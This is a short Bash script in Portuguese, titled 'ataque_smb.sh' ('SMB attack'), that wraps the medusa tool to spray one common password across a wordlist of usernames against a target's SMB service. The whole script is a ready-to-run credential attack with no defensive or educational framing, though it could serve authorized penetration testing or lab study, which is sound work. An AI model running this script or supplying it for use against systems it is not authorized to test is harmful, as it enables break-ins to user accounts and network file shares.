#!/bin/bash
ALVO=$1
SENHA=$2
if [ -z "$ALVO" ] || [ -z "$SENHA" ]; then
    echo "Uso: ./ataque_smb.sh <IP_DO_ALVO> <SENHA_COMUM>"
    exit 1
fi
medusa -h "$ALVO" -U ../wordlists/usuarios.txt -p "$SENHA" -M smbnt
